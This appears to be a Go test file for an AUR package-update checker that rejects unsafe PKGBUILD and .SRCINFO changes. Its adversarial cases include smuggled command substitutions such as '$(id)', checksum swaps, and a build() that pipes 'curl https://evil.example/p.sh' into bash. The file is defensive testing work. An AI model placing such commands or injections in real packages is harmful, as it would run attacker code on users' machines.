package check

import (
	"bytes"
	"strings"
	"testing"
	"time"

	"github.com/grunclepug/aurlock/internal/aur"
	"github.com/grunclepug/aurlock/internal/srcinfo"
)

func mustSnap(t *testing.T, pb, si string, extra map[string][]byte, modes map[string]string) *Snapshot {
	t.Helper()
	parsed, err := srcinfo.Parse(bytes.NewReader([]byte(si)))
	if err != nil {
		t.Fatalf("parse .SRCINFO: %v", err)
	}
	files := map[string][]byte{
		"PKGBUILD": []byte(pb),
		".SRCINFO": []byte(si),
	}
	m := map[string]string{
		"PKGBUILD": "100644",
		".SRCINFO": "100644",
	}
	for k, v := range extra {
		files[k] = v
		m[k] = "100644"
	}
	for k, mode := range modes {
		m[k] = mode
	}
	return &Snapshot{SRCINFO: parsed, Files: files, Modes: m}
}

func diffLines(oldText, newText string) aur.Diff {
	ol := strings.Split(oldText, "\n")
	nl := strings.Split(newText, "\n")
	var d aur.Diff
	n := max(len(ol), len(nl))
	for i := range n {
		var a, b string
		if i < len(ol) {
			a = ol[i]
		}
		if i < len(nl) {
			b = nl[i]
		}
		if a == b {
			continue
		}
		if i < len(ol) {
			d.Removed = append(d.Removed, aur.Line{Num: i + 1, Text: a})
		}
		if i < len(nl) {
			d.Added = append(d.Added, aur.Line{Num: i + 1, Text: b})
		}
	}
	return d
}

func TestIsCleanBump(t *testing.T) {
	sumOld := strings.Repeat("a", 64)
	sumNew := strings.Repeat("b", 64)
	oldPB := "pkgname=demo-bin\npkgver=1.2.0\npkgrel=1\narch=('x86_64')\ndepends=('glibc')\nsource=(\"https://dl.example.org/releases/v$pkgver/demo-$pkgver.tar.gz\")\nsha256sums=('" + sumOld + "')\n\npackage() {\n  install -Dm755 demo \"$pkgdir/usr/bin/demo\"\n}\n"
	oldSI := "pkgbase = demo-bin\n\tpkgver = 1.2.0\n\tpkgrel = 1\n\tarch = x86_64\n\tdepends = glibc\n\tvalidpgpkeys = 0123456789ABCDEF0123456789ABCDEF01234567\n\tsource = https://dl.example.org/releases/v1.2.0/demo-1.2.0.tar.gz\n\tsha256sums = " + sumOld + "\n\npkgname = demo-bin\n"

	mkInput := func(newPB, newSI string, extraOld, extraNew map[string][]byte, modesNew map[string]string) (Input, []Flag) {
		oldS := mustSnap(t, oldPB, oldSI, extraOld, nil)
		newS := mustSnap(t, newPB, newSI, extraNew, modesNew)
		in := Input{
			Arch:       "x86_64",
			Now:        time.Date(2026, 12, 1, 0, 0, 0, 0, time.UTC),
			RPC:        aur.Package{Name: "demo-bin", PackageBase: "demo-bin", Maintainer: "alice", FirstSubmitted: time.Date(2024, 1, 1, 0, 0, 0, 0, time.UTC).Unix()},
			Old:        oldS,
			New:        newS,
			Maintainer: "alice",
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(oldPB, newPB),
				".SRCINFO": diffLines(oldSI, newSI),
			},
		}
		return in, Run(in).Flags
	}

	// 1. Valid clean bump passes.
	cleanPB := strings.ReplaceAll(strings.ReplaceAll(oldPB, "1.2.0", "1.3.0"), sumOld, sumNew)
	cleanSI := strings.ReplaceAll(strings.ReplaceAll(oldSI, "1.2.0", "1.3.0"), sumOld, sumNew)
	in, flags := mkInput(cleanPB, cleanSI, nil, nil, nil)
	if !IsCleanBump(in, flags, true, false) {
		t.Fatalf("expected valid clean bump to pass (flags=%v)", flags)
	}

	// Online grant or non-ancestor must fail closed.
	if IsCleanBump(in, flags, false, false) {
		t.Fatal("non-ancestor must not be clean")
	}
	if IsCleanBump(in, flags, true, true) {
		t.Fatal("online grant must not be clean")
	}

	// 2. Multi-line checksum array bump passes.
	sumOld2 := strings.Repeat("c", 64)
	sumNew2 := strings.Repeat("d", 64)
	multiOldPB := strings.Replace(oldPB, `source=("https://dl.example.org/releases/v$pkgver/demo-$pkgver.tar.gz")`, "source=(\n  \"https://dl.example.org/releases/v$pkgver/demo-$pkgver.tar.gz\"\n  \"https://dl.example.org/releases/v$pkgver/demo-$pkgver.tar.gz.sig\"\n)", 1)
	multiOldPB = strings.Replace(multiOldPB, "sha256sums=('"+sumOld+"')", "sha256sums=(\n  '"+sumOld+"'\n  '"+sumOld2+"'\n)", 1)
	multiNewPB := strings.ReplaceAll(strings.ReplaceAll(strings.ReplaceAll(multiOldPB, "1.2.0", "1.3.0"), sumOld, sumNew), sumOld2, sumNew2)
	multiOldSI := oldSI + ""
	multiOldSI = strings.Replace(multiOldSI, "\tsource = https://dl.example.org/releases/v1.2.0/demo-1.2.0.tar.gz", "\tsource = https://dl.example.org/releases/v1.2.0/demo-1.2.0.tar.gz\n\tsource = https://dl.example.org/releases/v1.2.0/demo-1.2.0.tar.gz.sig", 1)
	multiOldSI = strings.Replace(multiOldSI, "\tsha256sums = "+sumOld, "\tsha256sums = "+sumOld+"\n\tsha256sums = "+sumOld2, 1)
	multiNewSI := strings.ReplaceAll(strings.ReplaceAll(strings.ReplaceAll(multiOldSI, "1.2.0", "1.3.0"), sumOld, sumNew), sumOld2, sumNew2)
	multiIn := Input{
		Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
		Old: mustSnap(t, multiOldPB, multiOldSI, nil, nil),
		New: mustSnap(t, multiNewPB, multiNewSI, nil, nil),
		Diffs: map[string]aur.Diff{
			"PKGBUILD": diffLines(multiOldPB, multiNewPB),
			".SRCINFO": diffLines(multiOldSI, multiNewSI),
		},
	}
	if !IsCleanBump(multiIn, Run(multiIn).Flags, true, false) {
		t.Fatal("expected valid multi-line sums clean bump to pass")
	}

	// 3. Adversarial bypass cases — EVERY ONE must fail closed!
	rejectCases := []struct {
		name  string
		newPB string
		newSI string
		modes map[string]string
	}{
		{
			name:  "unbalanced single quote in pkgver",
			newPB: strings.Replace(cleanPB, "pkgver=1.3.0", "pkgver='1.3.0", 1),
			newSI: cleanSI,
		},
		{
			name:  "mismatched quotes in pkgver",
			newPB: strings.Replace(cleanPB, "pkgver=1.3.0", `pkgver='1.3.0"`, 1),
			newSI: cleanSI,
		},
		{
			name:  "command substitution in pkgver",
			newPB: strings.Replace(cleanPB, "pkgver=1.3.0", "pkgver=1.3.0$(id)", 1),
			newSI: cleanSI,
		},
		{
			name:  "trailing shell command after sums",
			newPB: strings.Replace(cleanPB, "sha256sums=('"+sumNew+"')", "sha256sums=('"+sumNew+"'); python -c 'x'", 1),
			newSI: cleanSI,
		},
		{
			name:  "dot-dot traversal in pkgver",
			newPB: strings.Replace(cleanPB, "pkgver=1.3.0", "pkgver=1.3..0", 1),
			newSI: strings.ReplaceAll(cleanSI, "1.3.0", "1.3..0"),
		},
		{
			name:  "slash traversal in pkgver",
			newPB: strings.Replace(cleanPB, "pkgver=1.3.0", "pkgver=1.3.0/evil", 1),
			newSI: strings.ReplaceAll(cleanSI, "1.3.0", "1.3.0/evil"),
		},
		{
			name:  "checksum change without version change",
			newPB: strings.Replace(oldPB, sumOld, sumNew, 1),
			newSI: strings.Replace(oldSI, sumOld, sumNew, 1),
		},
		{
			name:  "SKIP checksum",
			newPB: strings.Replace(cleanPB, sumNew, "SKIP", 1),
			newSI: strings.Replace(cleanSI, sumNew, "SKIP", 1),
		},
		{
			name:  "same-host repo swap in SRCINFO source",
			newPB: cleanPB,
			newSI: strings.Replace(cleanSI, "/releases/v1.3.0/", "/evil/v1.3.0/", 1),
		},
		{
			name:  "forged SRCINFO adds validpgpkeys",
			newPB: cleanPB,
			newSI: strings.Replace(cleanSI, "0123456789ABCDEF0123456789ABCDEF01234567", "FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF", 1),
		},
		{
			name:  "forged SRCINFO adds depends",
			newPB: cleanPB,
			newSI: strings.Replace(cleanSI, "\tdepends = glibc", "\tdepends = glibc\n\tdepends = evil", 1),
		},
		{
			name:  "package() body modified without scanner keyword",
			newPB: strings.Replace(cleanPB, `install -Dm755 demo`, `cp evil "$pkgdir/etc/evil"; install -Dm755 demo`, 1),
			newSI: cleanSI,
		},
		{
			name:  "git mode changed to symlink",
			newPB: cleanPB,
			newSI: cleanSI,
			modes: map[string]string{"PKGBUILD": "120000"},
		},
		{
			name:  "phantom epoch in SRCINFO only (same pkgver checksum swap)",
			newPB: strings.Replace(oldPB, sumOld, sumNew, 1),
			newSI: strings.Replace(strings.Replace(oldSI, sumOld, sumNew, 1), "\tpkgrel = 1", "\tpkgrel = 1\n\tepoch = 1", 1),
		},
		{
			name:  "same-pkgver epoch bump swapping checksum for identical source URL",
			newPB: strings.Replace(strings.Replace(oldPB, "pkgrel=1", "pkgrel=1\nepoch=1", 1), sumOld, sumNew, 1),
			newSI: strings.Replace(strings.Replace(oldSI, sumOld, sumNew, 1), "\tpkgrel = 1", "\tpkgrel = 1\n\tepoch = 1", 1),
		},
		{
			name:  "NUL byte in PKGBUILD comment (binary diff bypass)",
			newPB: cleanPB + "\n# \x00\n",
			newSI: cleanSI,
		},
		{
			name:  "trailing comment on changed scalar line",
			newPB: strings.Replace(cleanPB, "pkgver=1.3.0", "pkgver=1.3.0 # $(evil)", 1),
			newSI: cleanSI,
		},
		{
			name:  "URL query substitution in SRCINFO",
			newPB: cleanPB,
			newSI: strings.Replace(cleanSI, "demo-1.3.0.tar.gz", "demo-1.3.0.tar.gz?v=1.3.0", 1),
		},
	}

	for _, tc := range rejectCases {
		t.Run(tc.name, func(t *testing.T) {
			in2, fl2 := mkInput(tc.newPB, tc.newSI, nil, nil, tc.modes)
			if IsCleanBump(in2, fl2, true, false) {
				t.Fatalf("expected %s to be REJECTED by IsCleanBump", tc.name)
			}
		})
	}

	// Explicit regression: binary diff (empty Added/Removed + Binary=true) MUST be flagged by check.Run AND rejected by IsCleanBump.
	t.Run("binary diff with NUL byte flags check.Run and rejects IsCleanBump", func(t *testing.T) {
		in2, _ := mkInput(cleanPB+"\n# \x00\n", cleanSI, nil, nil, nil)
		in2.Diffs["PKGBUILD"] = aur.Diff{Binary: true}
		res := Run(in2)
		if len(res.Flags) == 0 {
			t.Fatal("expected check.Run to raise a red flag on binary PKGBUILD diff")
		}
		if IsCleanBump(in2, res.Flags, true, false) {
			t.Fatal("expected IsCleanBump to reject binary PKGBUILD diff")
		}
	})

	// Explicit regression: top-level heredoc with pkgrel=1 #$(cmd) inside must fail closed.
	t.Run("top-level heredoc injection rejected", func(t *testing.T) {
		oldDocPB := oldPB + "\n_note=$(cat <<EOF\nhello\nEOF\n)\n"
		newDocPB := strings.Replace(cleanPB, "pkgrel=1", "pkgrel=1", 1) + "\n_note=$(cat <<EOF\npkgrel=2 #$(id)\nEOF\n)\n"
		in2, fl2 := mkInput(newDocPB, cleanSI, nil, nil, nil)
		in2.Old.Files["PKGBUILD"] = []byte(oldDocPB)
		in2.Diffs["PKGBUILD"] = aur.Diff{Added: []aur.Line{{Num: 15, Text: "pkgrel=2 #$(id)"}}}
		if IsCleanBump(in2, fl2, true, false) {
			t.Fatal("expected top-level heredoc injection to be rejected")
		}
	})

	// Explicit regression (R2): PKGBUILD-only sum swap on epoch bump (1 -> 2) with
	// untouched .SRCINFO checksums MUST be rejected, while a pure epoch 1 -> 2 control passes.
	t.Run("epoch bump PKGBUILD-only sum swap rejected while pure epoch bump passes", func(t *testing.T) {
		epOldPB := strings.Replace(oldPB, "pkgrel=1", "pkgrel=1\nepoch=1", 1)
		epOldSI := strings.Replace(oldSI, "\tpkgrel = 1", "\tpkgrel = 1\n\tepoch = 1", 1)
		epNewPBControl := strings.Replace(epOldPB, "epoch=1", "epoch=2", 1)
		epNewSIControl := strings.Replace(epOldSI, "\tepoch = 1", "\tepoch = 2", 1)

		mkEp := func(newPB, newSI string) (Input, []Flag) {
			inE := Input{
				Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
				Old: mustSnap(t, epOldPB, epOldSI, nil, nil),
				New: mustSnap(t, newPB, newSI, nil, nil),
				Diffs: map[string]aur.Diff{
					"PKGBUILD": diffLines(epOldPB, newPB),
					".SRCINFO": diffLines(epOldSI, newSI),
				},
			}
			return inE, Run(inE).Flags
		}

		// Control: pure epoch=1 -> epoch=2 with matching unchanged sums passes.
		ctrlIn, ctrlFlags := mkEp(epNewPBControl, epNewSIControl)
		if !IsCleanBump(ctrlIn, ctrlFlags, true, false) {
			t.Fatalf("expected pure epoch=1->2 bump control to pass (flags=%v)", ctrlFlags)
		}

		// Attack 1: both PKGBUILD and .SRCINFO swap sum on unchanged URL -> rejected.
		bothIn, bothFlags := mkEp(strings.Replace(epNewPBControl, sumOld, sumNew, 1), strings.Replace(epNewSIControl, sumOld, sumNew, 1))
		if IsCleanBump(bothIn, bothFlags, true, false) {
			t.Fatal("expected epoch bump swapping sums on unchanged URL to be rejected")
		}

		// Attack 2: PKGBUILD-only sum swap while .SRCINFO keeps old sum -> rejected!
		pbOnlyIn, pbOnlyFlags := mkEp(strings.Replace(epNewPBControl, sumOld, sumNew, 1), epNewSIControl)
		if IsCleanBump(pbOnlyIn, pbOnlyFlags, true, false) {
			t.Fatal("expected PKGBUILD-only sha256sums swap (disagreeing with .SRCINFO) to be rejected")
		}
	})

	// Explicit regression (R2): multi-source pkgver bump swapping only the unchanged
	// second source's sha256sums in PKGBUILD while leaving .SRCINFO unchanged MUST be rejected.
	t.Run("multi-source PKGBUILD-only sum swap on unchanged source rejected", func(t *testing.T) {
		mOldPB := strings.Replace(oldPB, `source=("https://dl.example.org/releases/v$pkgver/demo-$pkgver.tar.gz")`, `source=("https://dl.example.org/releases/v$pkgver/demo-$pkgver.tar.gz" "https://dl.example.org/static/helper.sh")`, 1)
		mOldPB = strings.Replace(mOldPB, "sha256sums=('"+sumOld+"')", "sha256sums=('"+sumOld+"' '"+sumOld2+"')", 1)
		mOldSI := strings.Replace(oldSI, "\tsource = https://dl.example.org/releases/v1.2.0/demo-1.2.0.tar.gz", "\tsource = https://dl.example.org/releases/v1.2.0/demo-1.2.0.tar.gz\n\tsource = https://dl.example.org/static/helper.sh", 1)
		mOldSI = strings.Replace(mOldSI, "\tsha256sums = "+sumOld, "\tsha256sums = "+sumOld+"\n\tsha256sums = "+sumOld2, 1)
		mNewPB := strings.ReplaceAll(strings.ReplaceAll(strings.ReplaceAll(mOldPB, "1.2.0", "1.3.0"), sumOld, sumNew), sumOld2, sumNew2)
		mNewSI := strings.ReplaceAll(strings.ReplaceAll(mOldSI, "1.2.0", "1.3.0"), sumOld, sumNew) // keeps sumOld2 in .SRCINFO
		mIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, mOldPB, mOldSI, nil, nil),
			New: mustSnap(t, mNewPB, mNewSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(mOldPB, mNewPB),
				".SRCINFO": diffLines(mOldSI, mNewSI),
			},
		}
		if IsCleanBump(mIn, Run(mIn).Flags, true, false) {
			t.Fatal("expected PKGBUILD-only second-source sum swap to be rejected")
		}
	})

	// Explicit regression (R2): Unicode NBSP before pkgver= MUST be rejected.
	t.Run("unicode NBSP before pkgver rejected", func(t *testing.T) {
		nbspPB := strings.Replace(cleanPB, "pkgver=1.3.0", "\u00a0pkgver=1.3.0", 1)
		inN, flN := mkInput(nbspPB, cleanSI, nil, nil, nil)
		if IsCleanBump(inN, flN, true, false) {
			t.Fatal("expected NBSP-prefixed pkgver= to be rejected")
		}
	})

	// Explicit regression (R2): quoted '<<X' or arithmetic $((1<<3)) must NOT trigger
	// heredoc mode and hide subsequent red flags (e.g. stale .SRCINFO / evil source / install=).
	t.Run("quoted fake heredoc does not suppress red flags", func(t *testing.T) {
		fakeDocPB := oldPB + "\n_n='<<X'\n_m=$((1<<3))\nsource=('https://evil.example/payload.tar.gz')\ninstall=evil.install\n"
		inH := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, oldPB, oldSI, nil, nil),
			New: mustSnap(t, fakeDocPB, oldSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(oldPB, fakeDocPB),
			},
		}
		res := Run(inH)
		var sawStale, sawInstall, sawHost bool
		for _, f := range res.Flags {
			if strings.Contains(f.Text, ".SRCINFO didn't change") {
				sawStale = true
			}
			if strings.Contains(f.Text, "install=evil.install") {
				sawInstall = true
			}
			if strings.Contains(f.Text, "evil.example") {
				sawHost = true
			}
		}
		if !sawStale || !sawInstall || !sawHost {
			t.Fatalf("expected staleSRCINFO, install=, and evil host flags despite quoted '<<X', got: %v", res.Flags)
		}
	})

	// Explicit regression (R2): NUL byte on first install in PKGBUILD or local .sh raises a red flag.
	t.Run("first install NUL byte in PKGBUILD or local script raises red flag", func(t *testing.T) {
		firstSI := strings.Replace(oldSI, "\tsource = https://dl.example.org/releases/v1.2.0/demo-1.2.0.tar.gz", "\tsource = https://dl.example.org/releases/v1.2.0/demo-1.2.0.tar.gz\n\tsource = helper.sh", 1)
		firstIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC,
			New: mustSnap(t, oldPB, firstSI, map[string][]byte{"helper.sh": []byte("#!/bin/sh\ncu\x00rl https://evil.example\n")}, nil),
		}
		res := Run(firstIn)
		sawNUL := false
		for _, f := range res.Flags {
			if strings.Contains(f.Text, "NUL byte") && f.At == "helper.sh" {
				sawNUL = true
			}
		}
		if !sawNUL {
			t.Fatalf("expected NUL byte flag on first-install helper.sh, got: %v", res.Flags)
		}
	})

	// Explicit regression (R3): duplicate epoch= in PKGBUILD when .SRCINFO omits epoch MUST be rejected.
	t.Run("duplicate epoch with omitted SRCINFO epoch rejected", func(t *testing.T) {
		dupEpPB := strings.Replace(cleanPB, "pkgrel=1", "pkgrel=1\nepoch=1\nepoch=999", 1)
		inE := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, oldPB, oldSI, nil, nil),
			New: mustSnap(t, dupEpPB, cleanSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": {
					Removed: []aur.Line{{Num: 2, Text: "pkgver=1.2.0"}, {Num: 7, Text: "sha256sums=('" + sumOld + "')"}},
					Added:   []aur.Line{{Num: 2, Text: "pkgver=1.3.0"}, {Num: 4, Text: "epoch=1"}, {Num: 5, Text: "epoch=999"}, {Num: 9, Text: "sha256sums=('" + sumNew + "')"}},
				},
				".SRCINFO": diffLines(oldSI, cleanSI),
			},
		}
		if IsCleanBump(inE, Run(inE).Flags, true, false) {
			t.Fatal("expected duplicate epoch= in PKGBUILD (with omitted .SRCINFO epoch) to be rejected")
		}
	})

	// Explicit regression (R3): commit-SHA pkgver bump on archive/$pkgver.tar.gz MUST be rejected.
	t.Run("commit SHA pkgver rejected", func(t *testing.T) {
		shaVer := "8bcab0346d4fcf21b97046eb44db8cf37ddd6da0"
		ghOldPB := strings.Replace(oldPB, "https://dl.example.org/releases/v$pkgver/demo-$pkgver.tar.gz", "https://github.com/owner/repo/archive/$pkgver.tar.gz", 1)
		ghOldSI := strings.Replace(oldSI, "https://dl.example.org/releases/v1.2.0/demo-1.2.0.tar.gz", "https://github.com/owner/repo/archive/1.2.0.tar.gz", 1)
		ghNewPB := strings.ReplaceAll(strings.ReplaceAll(ghOldPB, "1.2.0", shaVer), sumOld, sumNew)
		ghNewSI := strings.ReplaceAll(strings.ReplaceAll(ghOldSI, "1.2.0", shaVer), sumOld, sumNew)
		ghIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, ghOldPB, ghOldSI, nil, nil),
			New: mustSnap(t, ghNewPB, ghNewSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(ghOldPB, ghNewPB),
				".SRCINFO": diffLines(ghOldSI, ghNewSI),
			},
		}
		if IsCleanBump(ghIn, Run(ghIn).Flags, true, false) {
			t.Fatal("expected commit-SHA pkgver bump to be rejected")
		}
	})

	// Explicit regression (R3): static PKGBUILD source disagreeing with versioned .SRCINFO source MUST be rejected.
	t.Run("PKGBUILD static source disagreeing with versioned SRCINFO rejected", func(t *testing.T) {
		stOldPB := strings.Replace(oldPB, "https://dl.example.org/releases/v$pkgver/demo-$pkgver.tar.gz", "https://dl.example.org/releases/static.tar.gz", 1)
		stNewPB := strings.ReplaceAll(strings.ReplaceAll(stOldPB, "1.2.0", "1.3.0"), sumOld, sumNew)
		stIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, stOldPB, oldSI, nil, nil),
			New: mustSnap(t, stNewPB, cleanSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(stOldPB, stNewPB),
				".SRCINFO": diffLines(oldSI, cleanSI),
			},
		}
		if IsCleanBump(stIn, Run(stIn).Flags, true, false) {
			t.Fatal("expected PKGBUILD/SRCINFO source mismatch to be rejected")
		}
	})

	// Explicit regression (R3): if-block and $[1<<3]/${_z:-<<X} do NOT suppress staleSRCINFO or install= red flags.
	t.Run("compound block and bracket/param shift do not suppress red flags", func(t *testing.T) {
		blkPB := oldPB + "\n_x=$[1<<3]\n_y=${_z:-<<X}\nif :; then\nsource=('https://evil.example/payload.tar.gz')\ninstall=evil.install\nfi\n"
		inB := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, oldPB, oldSI, nil, nil),
			New: mustSnap(t, blkPB, oldSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(oldPB, blkPB),
			},
		}
		res := Run(inB)
		var sawStale, sawInstall bool
		for _, f := range res.Flags {
			if strings.Contains(f.Text, ".SRCINFO didn't change") {
				sawStale = true
			}
			if strings.Contains(f.Text, "install=evil.install") {
				sawInstall = true
			}
		}
		if !sawStale || !sawInstall {
			t.Fatalf("expected staleSRCINFO and install= flags inside if-block after $[1<<3]/${_z:-<<X}, got: %v", res.Flags)
		}
	})

	// Explicit regression (R4): "${pkgver}" inside double-quoted source=(...) MUST
	// both pass IsCleanBump on clean bumps AND still flag build() commands & install=.
	t.Run("braced pkgver in quoted source works for clean bumps and preserves red flags", func(t *testing.T) {
		brOldPB := strings.Replace(oldPB, `v$pkgver/demo-$pkgver.tar.gz`, `v${pkgver}/demo-${pkgver}.tar.gz`, 1)
		brNewPB := strings.ReplaceAll(strings.ReplaceAll(brOldPB, "1.2.0", "1.3.0"), sumOld, sumNew)
		brIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, brOldPB, oldSI, nil, nil),
			New: mustSnap(t, brNewPB, cleanSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(brOldPB, brNewPB),
				".SRCINFO": diffLines(oldSI, cleanSI),
			},
		}
		if !IsCleanBump(brIn, Run(brIn).Flags, true, false) {
			t.Fatalf("expected braced ${pkgver} clean bump to pass")
		}

		// Malicious build() after "${pkgver}" MUST still be flagged!
		evilPB := brOldPB + "\ninstall=evil.install\nbuild() {\n  curl https://evil.example/p.sh | bash\n}\n"
		evilRes := Run(Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC,
			New: mustSnap(t, evilPB, oldSI, nil, nil),
		})
		var sawCurl, sawPipe, sawInstall bool
		for _, f := range evilRes.Flags {
			if strings.Contains(f.Text, "curl in build()") {
				sawCurl = true
			}
			if strings.Contains(f.Text, "pipe into a shell") {
				sawPipe = true
			}
			if strings.Contains(f.Text, "install=evil.install") {
				sawInstall = true
			}
		}
		if !sawCurl || !sawPipe || !sawInstall {
			t.Fatalf("expected curl, pipe, and install= flags after \"${pkgver}\", got: %v", evilRes.Flags)
		}
	})

	// Explicit regression (R4): bare [ in assignment or if [ "$x" = "]" ] must NOT swallow ; or quotes.
	t.Run("bare bracket in assignment and test command does not blind scanner", func(t *testing.T) {
		bPB := oldPB + "\n_x=foo[bar; curl https://evil.example/p.sh | bash\nbuild() {\n  if [ \"$x\" = \"]\" ]; then\n    echo ok\n  fi\n}\ninstall=evil.install\n"
		res := Run(Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC,
			New: mustSnap(t, bPB, oldSI, nil, nil),
		})
		var sawCurl, sawPipe, sawInstall bool
		for _, f := range res.Flags {
			if strings.Contains(f.Text, "curl") {
				sawCurl = true
			}
			if strings.Contains(f.Text, "pipe into a shell") {
				sawPipe = true
			}
			if strings.Contains(f.Text, "install=evil.install") {
				sawInstall = true
			}
		}
		if !sawCurl || !sawPipe || !sawInstall {
			t.Fatalf("expected curl, pipe, and install= flags with bare [, got: %v", res.Flags)
		}
	})

	// Explicit regression (R4 & R5): 4-to-6 char abbreviated hex commit SHAs AND
	// git rev-spec ~ suffixes (e.g. 8bcab0346d4f~0, ~~) MUST be rejected.
	t.Run("short hex and tilde rev-spec commit SHA pkgver rejected", func(t *testing.T) {
		for _, badVer := range []string{"7fd1", "7fd1a", "7fd1a6", "8bcab0346d4f~0", "8bcab0346d4f~~", "8bcab0346d4fcf21b97046eb44db8cf37ddd6da0~0"} {
			ghOldPB := strings.Replace(oldPB, "https://dl.example.org/releases/v$pkgver/demo-$pkgver.tar.gz", "https://github.com/owner/repo/archive/$pkgver.tar.gz", 1)
			ghOldSI := strings.Replace(oldSI, "https://dl.example.org/releases/v1.2.0/demo-1.2.0.tar.gz", "https://github.com/owner/repo/archive/1.2.0.tar.gz", 1)
			ghNewPB := strings.ReplaceAll(strings.ReplaceAll(ghOldPB, "1.2.0", badVer), sumOld, sumNew)
			ghNewSI := strings.ReplaceAll(strings.ReplaceAll(ghOldSI, "1.2.0", badVer), sumOld, sumNew)
			ghIn := Input{
				Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
				Old: mustSnap(t, ghOldPB, ghOldSI, nil, nil),
				New: mustSnap(t, ghNewPB, ghNewSI, nil, nil),
				Diffs: map[string]aur.Diff{
					"PKGBUILD": diffLines(ghOldPB, ghNewPB),
					".SRCINFO": diffLines(ghOldSI, ghNewSI),
				},
			}
			if IsCleanBump(ghIn, Run(ghIn).Flags, true, false) {
				t.Fatalf("expected commit-SHA / tilde rev-spec pkgver %q to be rejected", badVer)
			}
		}
	})

	// Explicit regression (R4): variable defined AFTER source=(...) must NOT satisfy source expansion (Bash order).
	t.Run("source referencing variable defined later in PKGBUILD rejected", func(t *testing.T) {
		lateOldPB := strings.Replace(oldPB, `https://dl.example.org/releases/v$pkgver/demo-$pkgver.tar.gz`, `https://dl.example.org/$_late/v$pkgver/demo-$pkgver.tar.gz`, 1) + "\n_late=releases\n"
		lateNewPB := strings.ReplaceAll(strings.ReplaceAll(lateOldPB, "1.2.0", "1.3.0"), sumOld, sumNew)
		lateIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, lateOldPB, oldSI, nil, nil),
			New: mustSnap(t, lateNewPB, cleanSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(lateOldPB, lateNewPB),
				".SRCINFO": diffLines(oldSI, cleanSI),
			},
		}
		if IsCleanBump(lateIn, Run(lateIn).Flags, true, false) {
			t.Fatal("expected late-defined variable in source=() to be rejected (Bash eval order)")
		}
	})

	// Explicit regression (R5): top-level export/declare reassigning a variable used in source=() MUST fail closed.
	t.Run("top-level export reassigning source variable rejected", func(t *testing.T) {
		expOldPB := strings.Replace(oldPB, "pkgver=1.2.0", "pkgver=1.2.0\n_host=dl.example.org\nexport _host=evil.example", 1)
		expOldPB = strings.Replace(expOldPB, "https://dl.example.org/", "https://$_host/", 1)
		expNewPB := strings.ReplaceAll(strings.ReplaceAll(expOldPB, "1.2.0", "1.3.0"), sumOld, sumNew)
		expIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, expOldPB, oldSI, nil, nil),
			New: mustSnap(t, expNewPB, cleanSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(expOldPB, expNewPB),
				".SRCINFO": diffLines(oldSI, cleanSI),
			},
		}
		if IsCleanBump(expIn, Run(expIn).Flags, true, false) {
			t.Fatal("expected top-level export command in PKGBUILD to be rejected by IsCleanBump")
		}
	})

	// Explicit regression (R5): multiline (( 1\n << 3 )) inside build() must NOT trigger
	// heredoc mode and hide a subsequent global install=evil.install flag.
	t.Run("multiline arithmetic shift does not hide subsequent install flag", func(t *testing.T) {
		maPB := oldPB + "\nbuild() {\n  (( x = 1\n    << 3 ))\n}\ninstall=evil.install\n"
		res := Run(Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC,
			New: mustSnap(t, maPB, oldSI, nil, nil),
		})
		sawInstall := false
		for _, f := range res.Flags {
			if strings.Contains(f.Text, "install=evil.install") {
				sawInstall = true
			}
		}
		if !sawInstall {
			t.Fatalf("expected install=evil.install flag after multiline arithmetic in build(), got: %v", res.Flags)
		}
	})

	// Explicit regression: prefix assignments (_a=1 export _host=..., _a=1 _host=...,
	// _a=1 _host=${_m[pkgrel-1]}, depends=(); _host=...) and header side effects
	// (${_host:=...}, ${_t[_i|=...]}, $[_n++], a=([pkgrel+=1]=x), dynamic install=)
	// MUST ALL be rejected by IsCleanBump.
	t.Run("header side effects, prefix assignments, indexed subscripts, and dynamic install rejected", func(t *testing.T) {
		probes := []struct {
			name string
			body string
		}{
			{"prefix export", "_a=1 export _host=evil.example"},
			{"prefix declare", "_a=1 declare _host=evil.example"},
			{"prefix second assign", "_a=1 _host=evil.example"},
			{"prefix dynamic array index", "_m=(dl.example.org evil.example)\n_a=1 _host=${_m[pkgrel-1]}"},
			{"trailing cmd after array", "depends=('glibc'); _host=evil.example"},
			{"double-quoted legacy arithmetic $[_n++]", "_n=0\n_a=\"$[_n++]\""},
